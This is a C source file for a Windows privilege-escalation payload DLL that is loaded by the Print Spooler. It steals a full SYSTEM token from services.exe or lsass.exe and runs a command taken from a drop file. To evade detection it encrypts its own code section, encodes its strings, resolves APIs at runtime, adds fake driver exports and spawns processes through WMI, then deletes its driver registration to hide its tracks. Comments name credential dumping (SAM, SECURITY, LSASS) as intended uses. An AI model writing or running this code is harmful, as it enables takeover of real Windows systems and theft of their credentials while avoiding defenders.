/* SpoolKit payload DLL — hardened edition.
 *
 * Loaded by the Print Spooler (as SYSTEM). The spooler runs with a REDUCED
 * SYSTEM token (no SeBackup/SeDebug/SeRestore/etc. — only SeTcbPrivilege).
 * We leverage SeTcbPrivilege to duplicate a FULL SYSTEM token from
 * services.exe/lsass.exe/winlogon.exe, then run the command (read from a drop
 * file) under that full token, synchronously, so DllMain returns only after
 * the command has finished (the SpoolFool copy-files loader frees this DLL
 * as soon as DllMain returns — the work must complete inline).
 *
 * Build flavors (selected by payload_build.py with -D flags):
 *   PAYSEC_ENCRYPTED  payload lives in the .dat2 section, XOR-encrypted on
 *                     disk with a xorshift32 stream; the plaintext .text stub
 *                     decrypts it in place at load (code keeps its linked
 *                     addresses). Without this flag the payload compiles into
 *                     plain .text (no packing signals).
 *   PAYSEC_EXPORTS    add benign driver-style exports + version/manifest
 *                     resources so the PE looks like a normal driver DLL.
 *   PAYSEC_PADSTR     embed a driver-like plaintext string table (padding /
 *                     legitimacy).
 *
 * The import table contains ONLY kernel32!LoadLibraryA / GetProcAddress
 * (VirtualProtect only in the encrypted flavor): every other API is resolved
 * at runtime through GetProcAddress, and every string literal in this file is
 * XOR-encoded by the build transform (SDEC) and decoded at runtime. Nothing
 * payload-specific appears in plaintext on disk.
 *
 * Build: gcc -shared -nostdlib -fno-builtin -mno-stack-arg-probe -Os -s
 *        -o payload.dll payload.obf.c [-DPAYSEC_ENCRYPTED ...] [version.o]
 *        -lkernel32 -lgcc -Wl,-e,DllMain
 */
#include <windows.h>
#include <tlhelp32.h>

/* Section attribute for the payload code. Overridable with -DPAYSEC= (empty)
 * to compile everything into .text instead of the encrypted .dat2 section. */
#ifndef PAYSEC
#define PAYSEC __attribute__((section(".dat2"), used, noinline))
#endif

/* ------------------------------------------------------------------ */
/* Stub (.text, plaintext): entry point + in-place self-decryption     */
/* ------------------------------------------------------------------ */

#if defined(PAYSEC_ENCRYPTED)

#ifndef SPK_SEED
#define SPK_SEED 0x5EEDC0DEu
#endif

static unsigned int rng_state = SPK_SEED;

/* xorshift32 — mirrors payload_build.encrypt_section() exactly. */
static unsigned char nextkey(void)
{
    unsigned int x = rng_state;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    rng_state = x;
    return (unsigned char)(x & 0xFFu);
}

/* Locate the encrypted section and decrypt it in place. No string literals
 * here: the section name is compared byte-by-byte. */
static int DecryptSection(HMODULE mod)
{
    static const unsigned char want[8] = { '.', 'd', 'a', 't', '2', 0, 0, 0 };
    IMAGE_DOS_HEADER *dos;
    IMAGE_NT_HEADERS *nt;
    IMAGE_SECTION_HEADER *sec;
    unsigned int i, j;
    DWORD old;

    dos = (IMAGE_DOS_HEADER *)mod;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE)
        return 0;
    nt = (IMAGE_NT_HEADERS *)((unsigned char *)mod + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE)
        return 0;

    sec = IMAGE_FIRST_SECTION(nt);
    for (i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++)
    {
        int same = 1;
        for (j = 0; j < 8; j++)
            if (sec->Name[j] != want[j]) { same = 0; break; }
        if (!same)
            continue;

        {
            unsigned char *base = (unsigned char *)mod + sec->VirtualAddress;
            DWORD size = sec->SizeOfRawData;
            if (size == 0)
                return 0;
            if (!VirtualProtect(base, size, PAGE_EXECUTE_READWRITE, &old))
                return 0;
            rng_state = SPK_SEED;            /* deterministic stream restart */
            for (j = 0; j < size; j++)
                base[j] ^= nextkey();
            VirtualProtect(base, size, PAGE_EXECUTE_READ, &old);
            return 1;
        }
    }
    return 0;
}

#endif /* PAYSEC_ENCRYPTED */

/* Real payload entry — defined in the payload section. */
void PayloadMain(void);

#if defined(PAYSEC_EXPORTS)
/* Benign driver-style exports so the PE looks like a normal driver DLL.
 * They are never called by the spooler on the classic/GDL vectors; they
 * return failure codes so an accidental call is graceful. */
__declspec(dllexport) BOOL WINAPI DrvQueryDriverInfo(DWORD dwMode, PVOID pBuffer, DWORD cbBuf, PDWORD pcbNeeded)
{
    (void)dwMode; (void)pBuffer; (void)cbBuf;
    if (pcbNeeded) *pcbNeeded = 0;
    return FALSE;
}
__declspec(dllexport) BOOL WINAPI DrvDeviceCapabilities(HANDLE hPrinter, PVOID pDeviceName, WORD Capability, PVOID pOutput, PVOID pDevMode)
{
    (void)hPrinter; (void)pDeviceName; (void)Capability; (void)pOutput; (void)pDevMode;
    return FALSE;
}
__declspec(dllexport) BOOL WINAPI DrvConvertDevMode(PVOID pPrinterName, PVOID pdmIn, PVOID pdmOut, PLONG pcbNeeded, DWORD fMode)
{
    (void)pPrinterName; (void)pdmIn; (void)pdmOut; (void)pcbNeeded; (void)fMode;
    return FALSE;
}
__declspec(dllexport) int WINAPI GetDriverInfo(void)
{
    return 1;
}
#endif /* PAYSEC_EXPORTS */

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved)
{
    (void)hinstDLL;
    (void)lpvReserved;
    if (fdwReason == DLL_PROCESS_ATTACH)
    {
#if defined(PAYSEC_ENCRYPTED)
        if (DecryptSection(hinstDLL))
            PayloadMain();
#else
        PayloadMain();
#endif
    }
    return TRUE;
}

/* ------------------------------------------------------------------ */
/* Payload (encrypted .dat2 section, or plain .text in the plain       */
/* flavors)                                                            */
/* ------------------------------------------------------------------ */

/* Rotating decode buffers for the SDEC string transform. */
static char sbuf[8][512];

/* Decode an XOR-encoded string into its slot buffer. Inserted by the
 * build-time transform; slots rotate so several decodes can coexist in one
 * expression. */
static char *PAYSEC SDEC(int slot, unsigned char key, int n, const unsigned char *e)
{
    char *o = sbuf[slot];
    int i;
    for (i = 0; i < n; i++)
        o[i] = (char)(e[i] ^ key);
    o[n] = 0;
    return o;
}

/* ------------------------------------------------------------------ */
/* Runtime API resolution (dynamic imports)                            */
/* ------------------------------------------------------------------ */

typedef struct
{
    HANDLE (WINAPI *CreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
    BOOL   (WINAPI *ReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
    BOOL   (WINAPI *WriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
    BOOL   (WINAPI *CloseHandle)(HANDLE);
    BOOL   (WINAPI *CreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    BOOL   (WINAPI *CreateProcessAsUserA)(HANDLE, LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    DWORD  (WINAPI *WaitForSingleObject)(HANDLE, DWORD);
    HANDLE (WINAPI *OpenProcess)(DWORD, BOOL, DWORD);
    HANDLE (WINAPI *CreateToolhelp32Snapshot)(DWORD, DWORD);
    BOOL   (WINAPI *Process32First)(HANDLE, LPPROCESSENTRY32);
    BOOL   (WINAPI *Process32Next)(HANDLE, LPPROCESSENTRY32);
    BOOL   (WINAPI *OpenProcessToken)(HANDLE, DWORD, PHANDLE);
    BOOL   (WINAPI *DuplicateTokenEx)(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE);
    BOOL   (WINAPI *ImpersonateLoggedOnUser)(HANDLE);
    BOOL   (WINAPI *SetThreadToken)(PHANDLE, HANDLE);
    BOOL   (WINAPI *RevertToSelf)(void);
    /* WMI-mediated process creation (parent = wmiprvse.exe, not spoolsv) */
    LONG   (WINAPI *CoInitializeEx)(LPVOID, DWORD);
    LONG   (WINAPI *CoCreateInstance)(const void *, void *, DWORD, const void *, void **);
    LONG   (WINAPI *CoSetProxyBlanket)(void *, DWORD, DWORD, void *, DWORD, DWORD, void *, DWORD);
    void   (WINAPI *CoUninitialize)(void);
    int    (WINAPI *MultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);
    void * (WINAPI *SysAllocString)(const void *);
    void   (WINAPI *SysFreeString)(void *);
} API;

static API g;

static void *PAYSEC getapi(const char *mod, const char *name)
{
    HMODULE m = LoadLibraryA(mod);
    if (!m)
        return NULL;
    return (void *)GetProcAddress(m, name);
}

static void PAYSEC LoadApis(void)
{
    g.CreateFileA             = getapi("kernel32.dll", "CreateFileA");
    g.ReadFile                = getapi("kernel32.dll", "ReadFile");
    g.WriteFile               = getapi("kernel32.dll", "WriteFile");
    g.CloseHandle             = getapi("kernel32.dll", "CloseHandle");
    g.CreateProcessA          = getapi("kernel32.dll", "CreateProcessA");
    g.CreateProcessAsUserA    = getapi("kernel32.dll", "CreateProcessAsUserA");
    g.WaitForSingleObject     = getapi("kernel32.dll", "WaitForSingleObject");
    g.OpenProcess             = getapi("kernel32.dll", "OpenProcess");
    g.CreateToolhelp32Snapshot = getapi("kernel32.dll", "CreateToolhelp32Snapshot");
    g.Process32First          = getapi("kernel32.dll", "Process32First");
    g.Process32Next           = getapi("kernel32.dll", "Process32Next");
    g.OpenProcessToken        = getapi("advapi32.dll", "OpenProcessToken");
    g.DuplicateTokenEx        = getapi("advapi32.dll", "DuplicateTokenEx");
    g.ImpersonateLoggedOnUser = getapi("advapi32.dll", "ImpersonateLoggedOnUser");
    g.SetThreadToken          = getapi("advapi32.dll", "SetThreadToken");
    g.RevertToSelf            = getapi("advapi32.dll", "RevertToSelf");
    g.CoInitializeEx          = getapi("ole32.dll", "CoInitializeEx");
    g.CoCreateInstance        = getapi("ole32.dll", "CoCreateInstance");
    g.CoSetProxyBlanket       = getapi("ole32.dll", "CoSetProxyBlanket");
    g.CoUninitialize          = getapi("ole32.dll", "CoUninitialize");
    g.MultiByteToWideChar     = getapi("kernel32.dll", "MultiByteToWideChar");
    g.SysAllocString          = getapi("oleaut32.dll", "SysAllocString");
    g.SysFreeString           = getapi("oleaut32.dll", "SysFreeString");
}

/* ------------------------------------------------------------------ */
/* Tiny no-CRT helpers (build is -nostdlib)                            */
/* ------------------------------------------------------------------ */

/* Case-insensitive compare (replaces _stricmp). */
static int PAYSEC ieq(const char *a, const char *b)
{
    for (;;)
    {
        unsigned char ca = (unsigned char)*a++;
        unsigned char cb = (unsigned char)*b++;
        if (ca >= 'A' && ca <= 'Z') ca += 32;
        if (cb >= 'A' && cb <= 'Z') cb += 32;
        if (ca != cb) return 0;
        if (ca == 0) return 1;
    }
}

/* String length (replaces strlen). */
static size_t PAYSEC slen(const char *s)
{
    size_t n = 0;
    while (*s++) n++;
    return n;
}

/* Does the file exist? */
static int PAYSEC FileExists(const char *path)
{
    HANDLE h = g.CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                             OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h != INVALID_HANDLE_VALUE)
    {
        g.CloseHandle(h);
        return 1;
    }
    return 0;
}

/* pre + mid + post with a capacity cap (replaces _snprintf). */
static void PAYSEC bld(char *out, size_t cap, const char *pre, const char *mid, const char *post)
{
    size_t o = 0;
    const char *s;
    for (s = pre; *s && o + 1 < cap; s++) out[o++] = *s;
    for (s = mid; *s && o + 1 < cap; s++) out[o++] = *s;
    for (s = post; *s && o + 1 < cap; s++) out[o++] = *s;
    out[o] = 0;
}

/* ------------------------------------------------------------------ */
/* WMI process creation (T1047) — the created process is parented by   */
/* wmiprvse.exe instead of spoolsv.exe, avoiding the suspicious         */
/* spoolsv -> cmd.exe parent-child chain. Falls back gracefully.       */
/* ------------------------------------------------------------------ */

static HANDLE PAYSEC GetFullSystemToken(void);   /* defined below */

typedef struct { unsigned long D1; unsigned short D2, D3; unsigned char D4[8]; } GUIDX;

/* VARIANT (24 bytes on x64: 8-byte header + 16-byte union) */
typedef struct {
    unsigned short vt, r1, r2, r3;
    union { void *p; long l; unsigned char pad[16]; } u;
} VARX;

#define VT(p, i) (((void **)*(void **)(p))[i])

static const GUIDX CLSID_WbemLocator = { 0x4590f811u, 0x1d3a, 0x11d0, { 0x89,0x1f,0x00,0xaa,0x00,0x4b,0x2e,0x24 } };
static const GUIDX IID_IWbemLocator = { 0xdc12a687u, 0x737f, 0x11cf, { 0x88,0x4d,0x00,0xaa,0x00,0x4b,0x2e,0x24 } };

/* COM vtable entry signatures (x64: the interface pointer is arg 1) */
typedef LONG (WINAPI *pf_ConnectServer)(void *, void *, void *, void *, void *, LONG, void *, void *, void **);
typedef LONG (WINAPI *pf_GetObject)(void *, const void *, LONG, void *, void **, void **);
typedef LONG (WINAPI *pf_GetMethod)(void *, const void *, LONG, void **, void **);
typedef LONG (WINAPI *pf_Put)(void *, const void *, LONG, VARX *, LONG);
typedef LONG (WINAPI *pf_ExecMethod)(void *, const void *, const void *, LONG, void *, void *, void **, void **);
typedef LONG (WINAPI *pf_Get)(void *, const void *, LONG, VARX *, void *, void *);
typedef unsigned long (WINAPI *pf_Release)(void *);

/* Build a real UTF-16 BSTR from an ANSI string (SysAllocStringByteLen does
 * NOT convert; WMI needs genuine wide strings). */
static void *PAYSEC MkBstr(const char *ansi)
{
    static wchar_t wbuf[3000];
    int n = g.MultiByteToWideChar(0 /*CP_ACP*/, 0, ansi, -1, wbuf, 3000);
    if (n <= 0)
        return NULL;
    return g.SysAllocString(wbuf);
}

/* Spawn `cmdline` through WMI (Win32_Process.Create). Returns the new PID
 * (>0) on success, 0 on failure (caller falls back to direct spawn). */
static DWORD PAYSEC WmiSpawn(const char *cmdline)
{
    void *loc = NULL, *svc = NULL, *cls = NULL, *inst = NULL, *outp = NULL;
    void *ns = NULL, *cn = NULL, *mn = NULL, *pn = NULL, *rn = NULL, *in = NULL, *cml = NULL;
    VARX v, rv, pv;
    LONG hr;
    DWORD pid = 0;
    int i;
    int uninit = 0;
    int imping = 0;
    const char *s;

    for (i = 0; i < (int)sizeof(v); i++) ((unsigned char *)&v)[i] = 0;
    for (i = 0; i < (int)sizeof(rv); i++) ((unsigned char *)&rv)[i] = 0;
    for (i = 0; i < (int)sizeof(pv); i++) ((unsigned char *)&pv)[i] = 0;

    /* Impersonate the full SYSTEM token on this thread so the WMI provider
     * replicates it into the created process (SeBackupPrivilege etc. for
     * dump-creds / dump-lsass). Fails gracefully in non-SYSTEM contexts. */
    /* Impersonate the full SYSTEM token on this thread so the WMI provider
     * replicates it into the created process where possible (SeBackupPrivilege
     * etc. for dump-creds / dump-lsass). Fails gracefully in non-SYSTEM
     * contexts; the Win32_Process provider strips privileges on some builds,
     * so privilege-gated commands use the direct path instead (see RunCommand
     * and the ~m.fulltok flag). */
    {
        HANDLE ft = GetFullSystemToken();
        if (ft)
        {
            if (g.ImpersonateLoggedOnUser(ft))
            {
                imping = 1;
            }
            else
            {
                HANDLE it = NULL;
                if (g.DuplicateTokenEx(ft, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenImpersonation, &it))
                {
                    if (g.SetThreadToken(NULL, it))
                        imping = 1;
                    g.CloseHandle(it);
                }
            }
            g.CloseHandle(ft);
        }
    }

    hr = g.CoInitializeEx(NULL, 0);                          /* COINIT_MULTITHREADED */
    if (hr == 0 || hr == 1) uninit = 1;                       /* S_OK / S_FALSE */
    else if ((unsigned long)hr != 0x80010106uL) goto fail;    /* RPC_E_CHANGED_MODE: keep going, don't uninit */

    hr = g.CoCreateInstance(&CLSID_WbemLocator, NULL, 1 /*CLSCTX_INPROC_SERVER*/,
                            &IID_IWbemLocator, &loc);
    if (hr < 0 || !loc) goto fail;

    s = "ROOT\\CIMV2";    ns = MkBstr(s);
    s = "Win32_Process";  cn = MkBstr(s);
    s = "Create";         mn = MkBstr(s);
    s = "CommandLine";    pn = MkBstr(s);
    s = "ReturnValue";    rn = MkBstr(s);
    s = "ProcessId";      in = MkBstr(s);
    cml = MkBstr(cmdline);
    if (!ns || !cn || !mn || !pn || !rn || !in || !cml) goto fail;

    hr = ((pf_ConnectServer)VT(loc, 3))(loc, ns, NULL, NULL, NULL, 0, NULL, NULL, &svc);
    if (hr < 0 || !svc) goto fail;

    /* ExecMethod needs the proxy to impersonate the caller (spoolsv token);
     * without it WMI returns WBEM_E_ACCESS_DENIED. */
    hr = g.CoSetProxyBlanket(svc, 10 /*RPC_C_AUTHN_WINNT*/, 0 /*RPC_C_AUTHZ_NONE*/, NULL,
                             3 /*RPC_C_AUTHN_LEVEL_CALL*/, 3 /*RPC_C_IMP_LEVEL_IMPERSONATE*/,
                             NULL, 0 /*EOAC_NONE*/);
    if (hr < 0) goto fail;

    hr = ((pf_GetObject)VT(svc, 6))(svc, cn, 0, NULL, &cls, NULL);   /* GetObject("Win32_Process") */
    if (hr < 0 || !cls) goto fail;

    hr = ((pf_GetMethod)VT(cls, 19))(cls, mn, 0, &inst, NULL);      /* GetMethod("Create") in-params */
    if (hr < 0 || !inst) goto fail;

    v.vt = 8;                                                       /* VT_BSTR */
    v.u.p = cml;
    hr = ((pf_Put)VT(inst, 5))(inst, pn, 0, &v, 0);                 /* Put("CommandLine") */
    if (hr < 0) goto fail;

    hr = ((pf_ExecMethod)VT(svc, 24))(svc, cn, mn, 0, NULL, inst, &outp, NULL);
    if (hr < 0 || !outp) goto fail;

    hr = ((pf_Get)VT(outp, 4))(outp, rn, 0, &rv, NULL, NULL);       /* ReturnValue */
    if (hr >= 0 && rv.vt == 3 && rv.u.l == 0)                       /* VT_I4, 0 = success */
    {
        hr = ((pf_Get)VT(outp, 4))(outp, in, 0, &pv, NULL, NULL);   /* ProcessId */
        if (hr >= 0 && pv.vt == 3) pid = (DWORD)pv.u.l;
    }

fail:
    if (outp) ((pf_Release)VT(outp, 2))(outp);
    if (inst) ((pf_Release)VT(inst, 2))(inst);
    if (cls) ((pf_Release)VT(cls, 2))(cls);
    if (svc) ((pf_Release)VT(svc, 2))(svc);
    if (loc) ((pf_Release)VT(loc, 2))(loc);
    if (ns) g.SysFreeString(ns);
    if (cn) g.SysFreeString(cn);
    if (mn) g.SysFreeString(mn);
    if (pn) g.SysFreeString(pn);
    if (rn) g.SysFreeString(rn);
    if (in) g.SysFreeString(in);
    if (cml) g.SysFreeString(cml);
    if (uninit) g.CoUninitialize();
    if (imping) g.RevertToSelf();
    return pid;
}

/* ------------------------------------------------------------------ */
/* Payload logic                                                       */
/* ------------------------------------------------------------------ */

static DWORD PAYSEC FindSystemPid(const char *name)
{
    DWORD pid = 0;
    PROCESSENTRY32 pe;
    int i;
    HANDLE snap = g.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE)
        return 0;

    for (i = 0; i < (int)sizeof(pe); i++)
        ((unsigned char *)&pe)[i] = 0;
    pe.dwSize = sizeof(pe);

    if (g.Process32First(snap, &pe))
    {
        do {
            if (ieq(pe.szExeFile, name)) { pid = pe.th32ProcessID; break; }
        } while (g.Process32Next(snap, &pe));
    }
    g.CloseHandle(snap);
    return pid;
}

/* Duplicate a full-SYSTEM primary token (SeBackupPrivilege etc. present). */
static HANDLE PAYSEC GetFullSystemToken(void)
{
    const char *cand[4];
    int i;

    cand[0] = "services.exe";
    cand[1] = "lsass.exe";
    cand[2] = "winlogon.exe";
    cand[3] = "csrss.exe";

    for (i = 0; i < 4; i++)
    {
        DWORD pid = FindSystemPid(cand[i]);
        HANDLE hProc, hTok, hDup;
        if (!pid)
            continue;
        hProc = g.OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
        if (!hProc)
            continue;
        if (g.OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hTok))
        {
            if (g.DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &hDup))
            {
                g.CloseHandle(hTok);
                g.CloseHandle(hProc);
                return hDup;
            }
            g.CloseHandle(hTok);
        }
        g.CloseHandle(hProc);
    }
    return NULL;
}

/* Spawn a detached SYSTEM process (WMI first, then fallback: current token). */
static void PAYSEC SpawnDetached(const char *cmdline)
{
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    HANDLE tok;
    int i;

    if (WmiSpawn(cmdline))
        return;

    for (i = 0; i < (int)sizeof(si); i++) ((unsigned char *)&si)[i] = 0;
    si.cb = sizeof(si);
    for (i = 0; i < (int)sizeof(pi); i++) ((unsigned char *)&pi)[i] = 0;

    tok = GetFullSystemToken();
    if (tok)
    {
        g.CreateProcessAsUserA(tok, NULL, (LPSTR)cmdline, NULL, NULL, FALSE,
                               CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        g.CloseHandle(tok);
    }
    else
    {
        g.CreateProcessA(NULL, (LPSTR)cmdline, NULL, NULL, FALSE,
                         CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    }
    g.CloseHandle(pi.hProcess);
    g.CloseHandle(pi.hThread);
}

/* Delete the driver this DLL was loaded as (read from ~m.drvname). Runs as a
 * detached SYSTEM helper after a short delay, so a non-admin caller (who
 * cannot DeletePrinterDriverEx themselves) leaves no driver registration
 * behind, and so this DLL can be unloaded safely after the helper fires. */
static void PAYSEC CleanupDriver(void)
{
    char name[256];
    char del[900];
    HANDLE dn;
    DWORD n = 0;
    int i;

    for (i = 0; i < 256; i++) name[i] = 0;
    for (i = 0; i < 900; i++) del[i] = 0;

    dn = g.CreateFileA("C:\\Users\\Public\\~m.drvname", GENERIC_READ, FILE_SHARE_READ, NULL,
                       OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (dn == INVALID_HANDLE_VALUE)
        return;
    g.ReadFile(dn, name, 255, &n, NULL);
    g.CloseHandle(dn);
    if (n == 0)
        return;
    while (n > 0 && (name[n - 1] == '\r' || name[n - 1] == '\n'))
        name[--n] = 0;
    if (n == 0)
        return;

    bld(del, sizeof(del),
        "cmd.exe /c \"timeout /t 2 /nobreak >nul & rundll32 printui.dll,PrintUIEntry /dd /m ",
        name, " /q\"");
    SpawnDetached(del);
}

static DWORD WINAPI PAYSEC RunCommand(LPVOID lpParam)
{
    (void)lpParam;
    {
        static char cmd[2048];
        static char full[2800];
        HANDLE hFile = g.CreateFileA("C:\\Users\\Public\\~m.tmp", GENERIC_READ, FILE_SHARE_READ, NULL,
                                     OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile != INVALID_HANDLE_VALUE)
        {
            DWORD nRead = 0;
            g.ReadFile(hFile, cmd, sizeof(cmd) - 1, &nRead, NULL);
            g.CloseHandle(hFile);
            if (nRead > 0)
            {
                while (nRead > 0 && (cmd[nRead - 1] == '\r' || cmd[nRead - 1] == '\n'))
                    cmd[--nRead] = 0;
                if (nRead > 0)
                {
                    STARTUPINFOA si;
                    PROCESS_INFORMATION pi;
                    HANDLE fullTok;
                    BOOL ok = FALSE;
                    int i;

                    for (i = 0; i < (int)sizeof(si); i++) ((unsigned char *)&si)[i] = 0;
                    si.cb = sizeof(si);
                    for (i = 0; i < (int)sizeof(pi); i++) ((unsigned char *)&pi)[i] = 0;

                    bld(full, sizeof(full),
                        "cmd.exe /c \"", cmd, "\" > C:\\Users\\Public\\~m.log 2>&1");

                    /* Preferred path: WMI Win32_Process.Create — the child is
                     * parented by wmiprvse.exe (no spoolsv -> cmd.exe chain).
                     * Privilege-gated commands (dump-creds / dump-lsass /
                     * --full-token) bypass WMI: the provider strips token
                     * privileges on some builds, so they use the direct
                     * full-token spawn below. */
                    {
                        DWORD wpid = 0;
                        if (!FileExists("C:\\Users\\Public\\~m.fulltok"))
                            wpid = WmiSpawn(full);
                        if (wpid != 0)
                        {
                            HANDLE ph;
                            /* spawn marker: written as soon as the process is up */
                            {
                                HANDLE d = g.CreateFileA("C:\\Users\\Public\\~m.done", GENERIC_WRITE, 0, NULL,
                                                         CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
                                if (d != INVALID_HANDLE_VALUE)
                                    g.CloseHandle(d);
                            }

                            /* detached mode (~m.detach present): leave the child
                             * running and return so the spooler can unload this
                             * DLL safely. */
                            {
                                HANDLE det = g.CreateFileA("C:\\Users\\Public\\~m.detach", GENERIC_READ, 0, NULL,
                                                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
                                if (det != INVALID_HANDLE_VALUE)
                                {
                                    g.CloseHandle(det);
                                    CleanupDriver();
                                    return 0;
                                }
                            }

                            ph = g.OpenProcess(0x00100000 /*SYNCHRONIZE*/, FALSE, wpid);
                            if (ph != NULL)
                            {
                                g.WaitForSingleObject(ph, INFINITE);
                                g.CloseHandle(ph);
                            }

                            CleanupDriver();

                            /* completion marker */
                            {
                                HANDLE f = g.CreateFileA("C:\\Users\\Public\\~m.fin", GENERIC_WRITE, 0, NULL,
                                                         CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
                                if (f != INVALID_HANDLE_VALUE)
                                    g.CloseHandle(f);
                            }
                            return 0;
                        }
                    }

                    /* Fallback: direct spawn under a full-SYSTEM token so
                     * privilege-gated commands (reg save SAM/SECURITY,
                     * MiniDump, ...) succeed even when WMI is unavailable. */
                    {
                        STARTUPINFOA si;
                        PROCESS_INFORMATION pi;
                        HANDLE fullTok;
                        BOOL ok = FALSE;
                        int i;

                        for (i = 0; i < (int)sizeof(si); i++) ((unsigned char *)&si)[i] = 0;
                        si.cb = sizeof(si);
                        for (i = 0; i < (int)sizeof(pi); i++) ((unsigned char *)&pi)[i] = 0;

                        fullTok = GetFullSystemToken();
                        if (fullTok != NULL)
                        {
                            ok = g.CreateProcessAsUserA(fullTok, NULL, full, NULL, NULL, FALSE,
                                                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
                            g.CloseHandle(fullTok);
                        }
                        if (!ok)
                            ok = g.CreateProcessA(NULL, full, NULL, NULL, FALSE,
                                                  CREATE_NO_WINDOW, NULL, NULL, &si, &pi);

                        if (ok)
                        {
                            /* spawn marker: written as soon as the process is up */
                            {
                                HANDLE d = g.CreateFileA("C:\\Users\\Public\\~m.done", GENERIC_WRITE, 0, NULL,
                                                         CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
                                if (d != INVALID_HANDLE_VALUE)
                                    g.CloseHandle(d);
                            }

                            /* detached mode (~m.detach present): leave the child
                             * running and return so the spooler can unload this
                             * DLL safely. */
                            {
                                HANDLE det = g.CreateFileA("C:\\Users\\Public\\~m.detach", GENERIC_READ, 0, NULL,
                                                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
                                if (det != INVALID_HANDLE_VALUE)
                                {
                                    g.CloseHandle(det);
                                    g.CloseHandle(pi.hProcess);
                                    g.CloseHandle(pi.hThread);
                                    CleanupDriver();
                                    return 0;
                                }
                            }

                            g.WaitForSingleObject(pi.hProcess, INFINITE);
                            g.CloseHandle(pi.hProcess);
                            g.CloseHandle(pi.hThread);

                            CleanupDriver();

                            /* completion marker */
                            {
                                HANDLE f = g.CreateFileA("C:\\Users\\Public\\~m.fin", GENERIC_WRITE, 0, NULL,
                                                         CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
                                if (f != INVALID_HANDLE_VALUE)
                                    g.CloseHandle(f);
                            }
                        }
                    }
                }
            }
        }
    }
    return 0;
}

void PAYSEC PayloadMain(void)
{
    LoadApis();
    RunCommand(NULL);
}
